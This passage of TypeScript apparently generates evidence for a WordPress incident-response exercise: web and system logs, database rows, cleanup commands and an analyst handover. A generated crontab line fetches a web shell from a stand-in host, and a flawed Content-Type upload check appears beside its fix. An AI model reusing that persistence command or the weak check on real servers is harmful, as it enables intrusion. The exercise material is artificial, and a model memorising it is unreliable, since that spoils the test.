  const L = `${SITE}/wp-login.php`, A = `${SITE}/wp-admin/`;
  const heartbeats = (ip: string, ua: string, ref: string, from: number, to: number) => { for (let t = from; t < to; t += 60_000 + int(0, 900)) req(t, ip, "-", "POST", "/wp-admin/admin-ajax.php", "HTTP/2.0", 200, int(63, 140), ref, ua); };
  const login = (ip: string, ua: string, at: number) => {
    req(at - int(9000, 20000), ip, "-", "GET", "/wp-login.php", "HTTP/2.0", 200, 4893, "-", ua);
    req(at, ip, "-", "POST", "/wp-login.php", "HTTP/2.0", 302, 0, L, ua);
    req(at + 1000, ip, "-", "GET", "/wp-admin/", "HTTP/2.0", 200, int(51800, 52300), L, ua);
  };

  // bots reading the REST index, search engines and the feed readers
  for (let t = SNAP1 + int(60, 900) * 1000; t < END; t += int(1500, 3600) * 1000) req(t, pick(["192.0.2.83", "192.0.2.67", "198.51.100.31", "203.0.113.81"]), "-", "GET", "/wp-json/", "HTTP/1.1", 200, int(38500, 38900), "-", pick([PN.BOTS.google, PN.BOTS.bing, PN.BOTS.ahrefs]));
  // visitors sending the contact and demo forms (no attachments: a stored screenshot would be a
  // file under uploads with a ctime after the cleanup, and the snapshot holds none)
  for (let t = SNAP1 + int(600, 2400) * 1000; t < END; t += int(2400, 7200) * 1000) {
    const ip = `${pick(["192.0.2", "198.51.100", "203.0.113"])}.${int(11, 254)}`, path = pick(["/contact/", "/demo/"]), ua = pick(PN.BROWSERS)[0];
    if ([PH_IP, C_IP, OLD_OP, SPRAY_IP, OFFICE_IP, SERVER_IP].includes(ip)) continue;
    req(t, ip, "-", "POST", "/wp-json/starboard-forms/v1/submit", "HTTP/2.0", 200, 61, `${SITE}${path}`, ua);
  }

  // the first night's operator, still holding the stack-support cookie
  {
    const ua = B_BROWSER, U = `${SITE}/wp-admin/users.php`, UE = `${SITE}/wp-admin/user-edit.php?user_id=4&wp_http_referer=%2Fwp-admin%2Fusers.php`;
    req(D23(10, 19, 30), OLD_OP, "-", "GET", "/wp-admin/", "HTTP/2.0", 200, 51911, "-", ua);
    req(D23(10, 19, 31), OLD_OP, "-", "GET", "/wp-admin/load-styles.php?c=1&dir=ltr&load%5Bchunk_0%5D=dashicons,admin-bar,common,forms,admin-menu,dashboard,list-tables,edit,revisions,media,themes,about,nav-menus,wp-pointer,widgets&load%5Bchunk_1%5D=,site-icon,l10n,buttons,wp-auth-check&ver=6.8.3", "HTTP/2.0", 200, 88412, A, ua);
    req(D23(10, 19, 44), OLD_OP, "-", "GET", "/wp-admin/users.php", "HTTP/2.0", 200, 47206, A, ua);
    req(D23(10, 20, 2), OLD_OP, "-", "GET", "/wp-admin/user-edit.php?user_id=4&wp_http_referer=%2Fwp-admin%2Fusers.php", "HTTP/2.0", 200, 58833, U, ua);
    req(D23(10, 20, 3), OLD_OP, "-", "GET", "/wp-admin/load-scripts.php?c=1&load%5Bchunk_0%5D=jquery-core,jquery-migrate,utils,wp-api-request,user-profile,application-passwords&ver=6.8.3", "HTTP/2.0", 200, 41207, UE, ua);
    req(T_KEY, OLD_OP, "-", "POST", "/wp-json/wp/v2/users/4/application-passwords?_locale=user", "HTTP/2.0", 201, restBytes(appPwItem(4, { ...KEY_PH_DEPLOY, lastUsed: null, lastIp: null }, true)), UE, ua);
    req(D23(10, 21, 39), OLD_OP, "-", "POST", "/wp-admin/admin-ajax.php", "HTTP/2.0", 200, 63, UE, ua);
    req(T_KEYTEST, OLD_OP, "pixelharbor-dev", "GET", "/wp-json/wp/v2/users/me?context=edit", "HTTP/1.1", 200, 2398, "-", "curl/8.5.0");
    req(D23(10, 22, 41), OLD_OP, "-", "POST", "/wp-admin/admin-ajax.php", "HTTP/2.0", 200, 63, UE, ua);
    // after the new salts, the cookie is worthless
    req(D23(15, 2, 44), OLD_OP, "-", "GET", "/wp-admin/", "HTTP/2.0", 302, 0, "-", ua);
    req(D23(15, 2, 45), OLD_OP, "-", "GET", "/wp-login.php?redirect_to=https%3A%2F%2Fwww.rocketstack.io%2Fwp-admin%2F&reauth=1", "HTTP/2.0", 200, 4893, "-", ua);
  }
  // incident response from the office: the ops lead looks before the cleanup, rs-ops checks after it
  {
    const ua = "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0";
    login(OFFICE_IP, ua, D23(11, 40, 12));
    req(D23(11, 40, 40), OFFICE_IP, "-", "GET", "/wp-admin/users.php", "HTTP/2.0", 200, 49870, A, ua);
    req(D23(11, 41, 15), OFFICE_IP, "-", "GET", "/wp-admin/plugins.php", "HTTP/2.0", 200, 61224, `${SITE}/wp-admin/users.php`, ua);
    heartbeats(OFFICE_IP, ua, `${SITE}/wp-admin/plugins.php`, D23(11, 42, 15), D23(11, 58, 0));
    login(OFFICE_IP, ua, D23(13, 42, 10));
    req(D23(13, 42, 30), OFFICE_IP, "-", "GET", "/wp-admin/users.php", "HTTP/2.0", 200, 46411, A, ua);
    req(D23(13, 43, 2), OFFICE_IP, "-", "GET", "/wp-admin/plugins.php", "HTTP/2.0", 200, 60871, `${SITE}/wp-admin/users.php`, ua);
    heartbeats(OFFICE_IP, ua, `${SITE}/wp-admin/plugins.php`, D23(13, 44, 0), D23(13, 50, 0));
  }
  // Pixel Harbor: a login from its office, its own key, then its monitor every hour
  {
    const ua = PH_BROWSER, P = `${SITE}/wp-admin/profile.php`;
    login(PH_IP, ua, D23(15, 39, 51));
    req(D23(15, 40, 20), PH_IP, "-", "GET", "/wp-admin/profile.php", "HTTP/2.0", 200, 57940, A, ua);
    req(T_PHKEY, PH_IP, "-", "POST", "/wp-json/wp/v2/users/4/application-passwords?_locale=user", "HTTP/2.0", 201, restBytes(appPwItem(4, { ...KEY_PH_SITECHECK, lastUsed: null, lastIp: null }, true)), P, ua);
    heartbeats(PH_IP, ua, P, D23(15, 41, 40), D23(15, 44, 0));
    req(D23(15, 44, 12), PH_IP, "-", "GET", "/wp-login.php?action=logout&_wpnonce=4c1f0e9a2b", "HTTP/2.0", 302, 0, P, ua);
    for (let h = 16; h < 24; h++) req(h === 16 ? T_PHFIRST : D23(h, 5, 14) + int(0, 3000), PH_IP, "pixelharbor-dev", "GET", "/wp-json/wp/v2/plugins?context=edit", "HTTP/1.1", 200, int(7410, 7460), "-", PH_UA);
  }
  // the marketing manager signs in again with her new password
  {
    login(OFFICE_IP, ALVAREZ_UA, D23(15, 55, 8));
    heartbeats(OFFICE_IP, ALVAREZ_UA, `${SITE}/wp-admin/`, D23(15, 56, 0), D23(16, 10, 0));
  }
  // evening noise: xmlrpc and a throttled wp-login guesser
  {
    const ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36";
    let t = D23(17, 22, 3);
    for (let k = 0; k < 18; k++) { req(t, "192.0.2.214", "-", "POST", "/xmlrpc.php", "HTTP/1.1", 200, int(408, 3950), "-", ua); t += int(2500, 6000); }
    t = D23(20, 40, 11);
    const ua2 = "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0";
    let tokens = 6, last = t;
    for (let k = 0; k < 40; k++) {
      t += int(1500, 3200);
      tokens = Math.min(6, tokens + (t - last) / 10_000); last = t;
      if (tokens >= 1) { tokens -= 1; req(t, "203.0.113.177", "-", "POST", "/wp-login.php", "HTTP/1.1", 200, int(5012, 5030), L, ua2); }
      else req(t, "203.0.113.177", "-", "POST", "/wp-login.php", "HTTP/1.1", 503, PN.nginxPage("503 Service Temporarily Unavailable"), L, ua2);
    }
  }
  return out.filter(l => l.t >= SNAP1 && l.t < END).sort((a, b) => a.t - b.t || a.seq - b.seq).map(l => l.line);
}

// ─── auth.log and syslog: the first case's lines, then what came after ───────

function buildSystemLogs(seed: number) {
  const first = PN.systemLogs();
  const rnd = mulberry32(seed);
  const int = (a: number, b: number) => a + Math.floor(rnd() * (b - a + 1));
  interface Ev { t: number; seq: number; file: "auth" | "sys"; proc: string; msg: string }
  const evs: Ev[] = [];
  let seq = 0, uniq = 0;
  const key = () => `k${uniq++}`;
  const A = (t: number, proc: string, msg: string) => evs.push({ t, seq: seq++, file: "auth", proc, msg });
  const S = (t: number, proc: string, msg: string) => evs.push({ t, seq: seq++, file: "sys", proc, msg });
  const UID: Record<string, number> = { root: 0, "www-data": 33, "rs-ops": 1001 };
  const cron = (t: number, user: string, cmd: string, dur: number) => {
    const p = key();
    A(t, `CRON[#${p}]`, `pam_unix(cron:session): session opened for user ${user}(uid=${UID[user]}) by (uid=0)`);
    S(t, `CRON[#${p}+1]`, `(${user}) CMD (${cmd})`);
    A(t + dur * 1000, `CRON[#${p}]`, `pam_unix(cron:session): session closed for user ${user}`);
  };
  const shellCron = `curl -fsS http://static-cdn-node.example/k.txt -o ${DOCROOT}${SHELL_URI}`;
  const START = Date.UTC(2026, 10, 23, 9, 39);
  for (let m = START; m < SNAP2; m += 60_000) {
    const d = new Date(m), mm = d.getUTCMinutes(), hh = d.getUTCHours();
    const t = m + 1000 + int(0, 300);
    if (mm === 17) cron(t, "root", "   cd / && run-parts --report /etc/cron.hourly", 0);
    if (mm === 9 || mm === 39) cron(t, "root", "   [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi", 0);
    if (mm === 10 && hh === 3) cron(t, "root", "test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r", 0);
    if (mm === 25 && hh === 6) cron(t, "root", "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }", int(2, 9));
    // www-data's crontab ran until it was removed at 12:52:10
    if (m < CLEAN.crontab && mm % 15 === 0) cron(t, "www-data", shellCron, 1);
    if (mm === 9 || mm === 39) { S(t + 1500, "systemd[1]", "Starting Clean php session files..."); S(t + 1700, "systemd[1]", "phpsessionclean.service: Deactivated successfully."); S(t + 1700, "systemd[1]", "Finished Clean php session files."); }
  }
  for (const t of [D23(18, 51, 40), D24(6, 2, 17)]) { S(t, "systemd[1]", "Starting Certbot..."); S(t + 2400, "systemd[1]", "certbot.service: Deactivated successfully."); S(t + 2400, "systemd[1]", "Finished Certbot."); }
  const ROT_SYS = D24(0, 3, 38);
  S(ROT_SYS, "systemd[1]", "Starting Rotate log files...");
  S(ROT_SYS + 3000, "systemd[1]", "logrotate.service: Deactivated successfully.");
  S(ROT_SYS + 3000, "systemd[1]", "Finished Rotate log files.");
  // internet SSH noise (keys only, refused before a password is checked)
  const SCAN = ["192.0.2.77", "198.51.100.23", "203.0.113.150", "198.51.100.90", "203.0.113.31"];
  for (let t = START + int(10, 60) * 60_000; t < SNAP2; t += int(25, 140) * 60_000) {
    const ip = SCAN[int(0, SCAN.length - 1)], p = `#${key()}`, port = int(32768, 60999);
    const user = ["root", "admin", "ubuntu", "test", "oracle", "deploy", "git", "postgres"][int(0, 7)];
    if (user === "root") A(t, `sshd[${p}]`, `Connection closed by authenticating user root ${ip} port ${port} [preauth]`);
    else { A(t, `sshd[${p}]`, `Invalid user ${user} from ${ip} port ${port}`); A(t + 1000, `sshd[${p}]`, `Connection closed by invalid user ${user} ${ip} port ${port} [preauth]`); }
  }
  // rs-ops: the dump, the cleanup, this morning's collection
  let sess = 466;
  const ssh = (at: number, end: number | null, sudo: [number, string, string][]) => {
    const p = `#${key()}`, port = int(49152, 65535), s = sess++;
    A(at, `sshd[${p}]`, `Accepted publickey for rs-ops from ${OFFICE_IP} port ${port} ssh2: ED25519 SHA256:q2Yb7tWZf0hKx1dLr9mV3cS8pN4eJ6uA5gT0iBzQwPo`);
    A(at, `sshd[${p}]`, "pam_unix(sshd:session): session opened for user rs-ops(uid=1001) by (uid=0)");
    A(at, "systemd-logind[701]", `New session ${s} of user rs-ops.`);
    for (const [t, as, cmd] of sudo) {
      A(t, "sudo", `  rs-ops : TTY=pts/0 ; PWD=/home/rs-ops ; USER=${as} ; COMMAND=${cmd}`);
      A(t, "sudo", `pam_unix(sudo:session): session opened for user ${as}(uid=${UID[as]}) by rs-ops(uid=1001)`);
      A(t + int(1, 3) * 1000, "sudo", `pam_unix(sudo:session): session closed for user ${as}`);
    }
    if (end !== null) {
      A(end, `sshd[${p}]`, `Received disconnect from ${OFFICE_IP} port ${port}:11: disconnected by user`);
      A(end, `sshd[${p}]`, `Disconnected from user rs-ops ${OFFICE_IP} port ${port}`);
      A(end, `sshd[${p}]`, "pam_unix(sshd:session): session closed for user rs-ops");
      A(end, "systemd-logind[701]", `Session ${s} logged out. Waiting for processes to exit.`);
      A(end, "systemd-logind[701]", `Removed session ${s}.`);
    }
  };
  ssh(D23(9, 44, 50), D23(9, 47, 31), [
    [D23(9, 46, 5), "root", "/usr/bin/mysqldump --skip-extended-insert rs_wordpress wp_users wp_usermeta"],
    [D23(9, 46, 12), "root", `/usr/bin/mysqldump --skip-extended-insert --where=option_name IN ('siteurl','home','blogname','blogdescription','users_can_register','admin_email','default_role','active_plugins','template','stylesheet','timezone_string','uploads_use_yearmonth_folders','upload_path','auto_update_plugins','starboard_forms_settings','_site_transient_update_themes','_site_transient_update_plugins') rs_wordpress wp_options`],
  ]);
  const W = `${DOCROOT}/wp-content`;
  ssh(CLEAN.login, CLEAN.logout, [
    [D23(12, 51, 40), "root", "/usr/bin/crontab -l -u www-data"],
    [CLEAN.crontab, "root", "/usr/bin/crontab -r -u www-data"],
    [CLEAN.rm, "root", `/usr/bin/rm ${DOCROOT}${SHELL_URI}`],
    [CLEAN.vi, "root", "/usr/bin/vi /etc/nginx/sites-available/rocketstack.io"],
    [CLEAN.nginxT, "root", "/usr/sbin/nginx -t"],
    [CLEAN.reload, "root", "/usr/bin/systemctl reload nginx"],
    [CLEAN.deluser, "www-data", `/usr/local/bin/wp user delete stack-support --reassign=1 --path=${DOCROOT}`],
    [CLEAN.footer, "www-data", `/usr/bin/cp /home/rs-ops/deploy-3.4.2/footer.php ${W}/themes/rocketstack-marketing/footer.php`],
    [CLEAN.update, "www-data", `/usr/local/bin/wp plugin update starboard-forms --path=${DOCROOT}`],
    [CLEAN.mysql, "root", "/usr/bin/mysql rs_wordpress"],
    [CLEAN.wpconfigVi, "root", `/usr/bin/vi ${DOCROOT}/wp-config.php`],
    [CLEAN.reset, "www-data", `/usr/local/bin/wp user reset-password rs-webadmin j.alvarez pixelharbor-dev --skip-email --show-password --path=${DOCROOT}`],
    [CLEAN.fpm, "root", "/usr/bin/systemctl restart php8.1-fpm"],
    [CLEAN.mu, "www-data", `/usr/bin/cp /home/rs-ops/host-2211/rs-cache-headers.php ${W}/mu-plugins/rs-cache-headers.php`],
    [CLEAN.check, "root", "/usr/bin/crontab -l -u www-data"],
    [CLEAN.list, "www-data", `/usr/local/bin/wp user list --role=administrator --path=${DOCROOT}`],
  ]);
  S(CLEAN.crontab, `crontab[#${key()}]`, "(root) DELETE (www-data)");
  S(D23(12, 51, 40), `crontab[#${key()}]`, "(root) LIST (www-data)");
  S(CLEAN.check, `crontab[#${key()}]`, "(root) LIST (www-data)");
  S(CLEAN.reload, "systemd[1]", "Reloading A high performance web server and a reverse proxy server...");
  S(CLEAN.reload + 120, "systemd[1]", "Reloaded A high performance web server and a reverse proxy server.");
  S(CLEAN.fpm, "systemd[1]", "Stopping The PHP 8.1 FastCGI Process Manager...");
  S(CLEAN.fpm + 310, "systemd[1]", "php8.1-fpm.service: Deactivated successfully.");
  S(CLEAN.fpm + 310, "systemd[1]", "Stopped The PHP 8.1 FastCGI Process Manager.");
  S(CLEAN.fpm + 330, "systemd[1]", "Starting The PHP 8.1 FastCGI Process Manager...");
  S(CLEAN.fpm + 690, "systemd[1]", "Started The PHP 8.1 FastCGI Process Manager.");
  ssh(D24(8, 55, 12), null, [
    [D24(8, 56, 40), "root", "/usr/bin/tail -n 100 /var/log/nginx/access.log"],
    [D24(9, 12, 31), "root", "/usr/local/sbin/rs-snapshot-request --case RS-IR-2611-0318"],
  ]);

  evs.sort((a, b) => a.t - b.t || a.seq - b.seq);
  // Process ids carry on from the first case's last one, and only grow.
  const used = [...first.auth, ...first.syslog].flatMap(l => [...l.matchAll(/\[(\d+)\]:/g)].map(m => Number(m[1])));
  let pid = Math.max(...used) + 37;
  const pids = new Map<string, number>();
  const lines = evs.filter(e => e.t < SNAP2).map(e => {
    const proc = e.proc.replace(/#(k\d+)(\+1)?/, (_m, k: string, plus?: string) => {
      let p = pids.get(k);
      if (p === undefined) { pid += int(2, 40); p = pid; pids.set(k, p); pid += 1; }
      return String(plus ? p + 1 : p);
    });
    return { e, line: `${syslogStamp(e.t)} ${HOST} ${proc}: ${e.msg}` };
  });
  const sys = lines.filter(l => l.e.file === "sys");
  return {
    auth: [...first.auth, ...lines.filter(l => l.e.file === "auth").map(l => l.line)],
    syslog1: [...first.syslog, ...sys.filter(l => l.e.t < ROT_SYS).map(l => l.line)],
    syslog: sys.filter(l => l.e.t >= ROT_SYS).map(l => l.line),
  };
}

// ─── The database the morning after ──────────────────────────────────────────

const HEX = "0123456789abcdef";
const B64 = "./ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
const B64URL = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

/** One application password as WP_Application_Passwords::create_new_application_password() stores it. */
const appPw = (uuid: string, name: string, hash: string, created: number, lastUsed: number | null, lastIp: string | null) =>
  ({ __assoc: [["uuid", uuid], ["app_id", ""], ["name", name], ["password", hash], ["created", created], ["last_used", lastUsed], ["last_ip", lastIp]] });

function buildDb(seed: number): WpDbRecords {
  const rnd = mulberry32(seed);
  const pick = (s: string, n: number) => Array.from({ length: n }, () => s[Math.floor(rnd() * s.length)]).join("");
  const bcrypt = () => `$wp$2y$10$${pick(B64, 53)}`;
  // wp_fast_hash(): "$generic$" and 30 bytes of BLAKE2b in URL-safe base64 without padding (40 characters).
  const fast = () => `$generic$${pick(B64URL, 40)}`;
  const day1 = PN.db();
  const users = day1.users.filter(u => u.ID !== 9).map(u => ([1, 2, 4].includes(u.ID) ? { ...u, user_pass: bcrypt() } : u));
  const usermeta: WpMetaRow[] = day1.usermeta.filter(m => m.user_id !== 9).map(m => ({ ...m }));
  let next = Math.max(...day1.usermeta.map(m => m.umeta_id)) + 1;
  // A session_tokens value is "a:N:{ENTRIES}"; each entry is one login (verifier => expiration, ip, ua, login).
  const entry = (ip: string, ua: string, login: number) => phpSerialize({ __assoc: [[pick(HEX, 64), { __assoc: [["expiration", login + 2 * 86400], ["ip", ip], ["ua", ua], ["login", login]] }]] } as never).slice(5, -1);
  const tokens = (...entries: string[]) => `a:${entries.length}:{${entries.join("")}}`;
  // New salts make every cookie fail verification but do not delete the stored token rows, so a
  // token stays until it expires or its owner logs out (logging out of the last session deletes the row).
  // j.alvarez: yesterday's 08:31 token, now useless, and her new login at 15:55:08.
  const julia = usermeta.find(m => m.user_id === 2 && m.meta_key === "session_tokens")!;
  julia.meta_value = tokens(julia.meta_value.slice(5, -1), entry(OFFICE_IP, ALVAREZ_UA, unix(D23(15, 55, 8))));
  // pixelharbor-dev: the key made at 10:21:07, then (same row) Pixel Harbor's own at 15:41:26.
  // Its 15:39 session ended with the 15:44 logout, so it has no session_tokens row.
  const stored = (k: typeof KEY_PH_DEPLOY | typeof KEY_SPARE) => appPw(k.uuid, k.name, fast(), k.created, k.lastUsed, k.lastIp);
  const phKeys = phpSerialize([stored(KEY_PH_DEPLOY), stored(KEY_PH_SITECHECK)] as never);
  usermeta.push({ umeta_id: next++, user_id: 4, meta_key: "_application_passwords", meta_value: phKeys });
  // rs-webadmin: the ops lead's look at 11:40 and rs-ops's check at 13:42, both from the office.
  const OPS_UA = "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0";
  usermeta.push({ umeta_id: next++, user_id: 1, meta_key: "session_tokens", meta_value: tokens(entry(OFFICE_IP, OPS_UA, unix(D23(11, 40, 12))), entry(OFFICE_IP, OPS_UA, unix(D23(13, 42, 10)))) });
  usermeta.push({ umeta_id: next++, user_id: 1, meta_key: "_application_passwords", meta_value: phpSerialize([stored(KEY_SPARE)] as never) });
  usermeta.sort((a, b) => a.user_id - b.user_id || a.umeta_id - b.umeta_id);

  const obj = (cls: string, props: [string, PhpValue][]): PhpValue => ({ __class: cls, props });
  const upd = (slug: string, file: string, ver: string): PhpValue => obj("stdClass", [
    ["id", `w.org/plugins/${slug}`], ["slug", slug], ["plugin", file], ["new_version", ver], ["url", `https://wordpress.org/plugins/${slug}/`],
    ["package", `https://downloads.wordpress.org/plugin/${slug}.${ver}.zip`], ["tested", "6.8.3"], ["requires_php", "7.4"],
  ]);
  const checked = { __assoc: [["akismet/akismet.php", "5.5"], ["hello.php", "1.7.2"], ["redirection/redirection.php", "5.5.2"], ["starboard-forms/starboard-forms.php", "2.4.2"], ["wp-mail-smtp/wp_mail_smtp.php", "4.6.0"], ["wordpress-seo/wp-seo.php", "26.2"]] };
  const transient = phpSerialize(obj("stdClass", [
    ["last_checked", unix(D23(13, 14, 5))],
    ["checked", checked as never],
    ["response", { __assoc: [["wordpress-seo/wp-seo.php", upd("wordpress-seo", "wordpress-seo/wp-seo.php", "26.4")]] } as never],
    ["translations", []],
    ["no_update", { __assoc: [["akismet/akismet.php", upd("akismet", "akismet/akismet.php", "5.5")], ["redirection/redirection.php", upd("redirection", "redirection/redirection.php", "5.5.2")], ["starboard-forms/starboard-forms.php", upd("starboard-forms", "starboard-forms/starboard-forms.php", "2.4.2")]] } as never],
  ]));
  const sidebars = phpSerialize({ __assoc: [
    ["wp_inactive_widgets", []], ["footer-1", ["nav_menu-2"]], ["footer-2", ["nav_menu-3"]], ["footer-3", ["text-2", "custom_html-2", "custom_html-3"]], ["array_version", 3],
  ] } as never);
  const STATUS = `<!-- Status badge (MKT-430) --><div id="rs-status-badge"></div><script src="https://status.rocketstack.io/embed/badge.js" async></script>`;
  const custom = phpSerialize({ __assoc: [[2, { __assoc: [["title", ""], ["content", STATUS]] }], [3, { __assoc: [["title", ""], ["content", WIDGET_JS]] }], ["_multiwidget", 1]] } as never);
  const text = phpSerialize({ __assoc: [[2, { __assoc: [["title", "Talk to us"], ["text", "<p>sales@rocketstack.io<br>+1 555 0142</p>"], ["filter", true], ["visual", true]] }], ["_multiwidget", 1]] } as never);
  const nav = phpSerialize({ __assoc: [[2, { __assoc: [["title", "Product"], ["nav_menu", 12]] }], [3, { __assoc: [["title", "Company"], ["nav_menu", 13]] }], ["_multiwidget", 1]] } as never);
  const options: WpOptionRow[] = day1.options.map(o => (o.option_name === "_site_transient_update_plugins" ? { ...o, option_value: transient } : { ...o }));
  options.push(
    { option_id: 98, option_name: "sidebars_widgets", option_value: sidebars, autoload: "yes" },
    { option_id: 101, option_name: "widget_text", option_value: text, autoload: "yes" },
    { option_id: 104, option_name: "widget_custom_html", option_value: custom, autoload: "yes" },
    { option_id: 110, option_name: "widget_nav_menu", option_value: nav, autoload: "yes" },
  );
  options.sort((a, b) => a.option_id - b.option_id);
  return { kind: "wp-db", path: `${BASE}${DOCROOT}`, prefix: "wp_", users, usermeta, options };
}

// ─── Files that changed in the cleanup ───────────────────────────────────────

const SBF_README_242 = `=== Starboard Forms ===
Contributors: starboardlabs
Tags: contact form, forms, file upload, attachments
Requires at least: 6.2
Tested up to: 6.8
Requires PHP: 7.4
Stable tag: 2.4.2
License: GPLv2 or later

Contact and demo-request forms with file attachments, spam filtering and email notifications.

== Description ==

Starboard Forms adds a [starboard_form] shortcode for contact and demo-request forms.
Visitors can attach screenshots before they submit; attachments are stored under
wp-content/uploads/starboard-forms/ and linked in the notification email.

== Changelog ==

= 2.4.2 =
* Security: attachments are checked by their real extension and content, and only
  image types are stored. Update as soon as possible.

= 2.4.1 =
* Fix: attachment URLs on sites with a custom uploads folder.

= 2.4.0 =
* New: attachments are uploaded through the REST API before the form is sent.
* New: maximum attachment size setting.
`;

const SBF_TYPE_CHECK_OLD = `		// Only images may be attached to a form.
		if ( 0 !== strpos( $file['type'], 'image/' ) ) {
			return new WP_Error( 'sbf_bad_type', __( 'Only images can be attached.', 'starboard-forms' ), array( 'status' => 415 ) );
		}`;
const SBF_TYPE_CHECK_NEW = `		// Only images may be attached to a form: judge the real extension and content, never the client's Content-Type.
		$check = wp_check_filetype_and_ext( $file['tmp_name'], $file['name'], array(
			'jpg|jpeg|jpe' => 'image/jpeg',
			'png'          => 'image/png',
			'gif'          => 'image/gif',
			'webp'         => 'image/webp',
		) );
		if ( empty( $check['ext'] ) || empty( $check['type'] ) ) {
			return new WP_Error( 'sbf_bad_type', __( 'Only images can be attached.', 'starboard-forms' ), array( 'status' => 415 ) );
		}
		$file['name'] = ! empty( $check['proper_filename'] ) ? $check['proper_filename'] : $file['name'];`;

const MU_HEADERS = `<?php
/**
 * Plugin Name: RocketStack Cache Headers
 * Description: Long cache lifetimes for theme assets and the hosting security-header baseline.
 * Version: 1.1.0
 * Change: HOST-2211 (hosting baseline, 2026-11)
 */
add_filter( 'wp_headers', function ( $h ) {
	$h['X-Content-Type-Options'] = 'nosniff';
	$h['Referrer-Policy']        = 'strict-origin-when-cross-origin';
	$h['X-Frame-Options']        = 'SAMEORIGIN';
	$h['Permissions-Policy']     = 'camera=(), microphone=(), geolocation=()';
	return $h;
} );
`;

const NGINX_DENY = `    # RS-IR-2611-0312: nothing under uploads is ever run as PHP
    location ~* ^/wp-content/uploads/.*\\.php$ {
        deny all;
    }

`;

function wpConfig(old: string, rnd: () => number): string {
  const pick = (s: string, n: number) => Array.from({ length: n }, () => s[Math.floor(rnd() * s.length)]).join("");
  const SALT = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#%^&*()-_=+[]{}<>~;:,.|";
  let s = old.replace(/define\( 'DB_PASSWORD', '[^']*' \);/, `define( 'DB_PASSWORD', '${pick("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789", 6)}-${pick("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789", 6)}-${pick("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789", 6)}' );`);
  s = s.replace(/(define\( '(?:AUTH|SECURE_AUTH|LOGGED_IN|NONCE)_(?:KEY|SALT)',\s+)'[^']*'/g, (_m, pre: string) => `${pre}'${pick(SALT, 64)}'`);
  s = s.replace("define( 'DISALLOW_FILE_EDIT', false );", "define( 'DISALLOW_FILE_EDIT', true ); // RS-IR-2611-0312");
  return s;
}

const HANDOVER = `RocketStack Technologies - Security Operations
HANDOVER  case RS-IR-2611-0312  rs-mkt-web01 (www.rocketstack.io marketing site)
From:     the analyst on the case
To:       the morning shift; Shira Golan (SOC Lead)
Written:  Mon 23 Nov 2026 16:20 UTC
Status:   contained, monitoring

1. What happened (all times UTC, 23 November)
   02:41:54  Starboard Forms 2.4.1's upload route stored img-cache-5c1e.php
             (from 198.51.100.77). Anyone could call the route; it trusted the
             client's Content-Type.
   02:52 to 03:29  twelve commands through the shell from 203.0.113.140: read
             wp-config.php, created the administrator stack-support (03:04:37),
             copied header.php's times onto footer.php, installed a www-data
             crontab that downloaded the shell again every 15 minutes.
   03:12:58  stack-support logged in to wp-admin from 203.0.113.140 (Firefox).
   03:19:46  footer.php saved in the theme file editor: a redirect for visitors
             arriving from a search engine.
   Root causes: an unpatched plugin, nginx willing to run PHP from uploads,
   the theme file editor left on.

2. What we did (rs-ops over SSH; every command is in auth.log)
   12:52  removed www-data's crontab (crontab -r -u www-data)
   12:54  deleted img-cache-5c1e.php
   12:58  nginx: PHP under /wp-content/uploads/ refused (deny all); reloaded
   13:03  deleted stack-support (wp user delete --reassign=1); its sessions
          went with it
   13:10  footer.php put back from the 3.4.2 deploy copy
   13:14  Starboard Forms updated to 2.4.2
   13:20  wp-config.php: new database password, new keys and salts,
          DISALLOW_FILE_EDIT true
   13:22  new passwords for the three remaining administrators
          (wp user reset-password)
   13:24  php8.1-fpm restarted (clears OPcache)
   Also, not ours: at 13:31 hosting rolled out their header baseline to the
   must-use plugin rs-cache-headers.php (change HOST-2211, reviewed).

3. Checks after the cleanup
   - wp user list --role=administrator: rs-webadmin, j.alvarez,
     pixelharbor-dev. All three known.
   - crontab -l -u www-data: no crontab for www-data.
   - find wp-content -newerct '2026-11-23 13:35': nothing.
   - 15:02:44 203.0.113.140 came back to /wp-admin/ with its old cookie and
     was sent to the login page (302). The new salts killed every login
     cookie, so every session they had is dead.

4. Detections added in the SIEM (name: what fires it)
   D1 WEB-UPLOADS-PHP     a 200 response to any .php path under
                          /wp-content/uploads/
   D2 WP-LOGIN-NEW-IP     POST /wp-login.php answered 302 from an address other
                          than the office (198.51.100.24) or 10.40.0.0/24
   D3 WP-NEW-ADMIN        the daily wp user list --role=administrator differs
                          from the day before
   D4 WWW-DATA-CRON       syslog: crontab REPLACE by www-data, or a CRON CMD
                          run as www-data
   D5 THEME-INTEGRITY     nightly at 02:00: find wp-content/themes
                          wp-content/plugins wp-content/mu-plugins -newerct
                          (the previous run; the first run compares with
                          13:35 today, the end of the cleanup); any hit is
                          an alert
   D2 fired once, at 15:39, on Pixel Harbor signing in from their office
   (192.0.2.205): expected, closed as benign.

5. Agreed with Shira
   - Pixel Harbor keep their administrator account (they maintain the theme).
     At 15:41 they added an application password, "PH SiteCheck", for their
     monitor, which reads the plugin list every hour from 192.0.2.205.
     Approved under CHG-7731.
   - Open: whether the agency needs administrator rights at all (Shira).
`;

const README = `RocketStack Technologies - Security Operations
Evidence: rs-mkt-web01 (www.rocketstack.io marketing site), second collection
Case: RS-IR-2611-0318 (follows RS-IR-2611-0312)
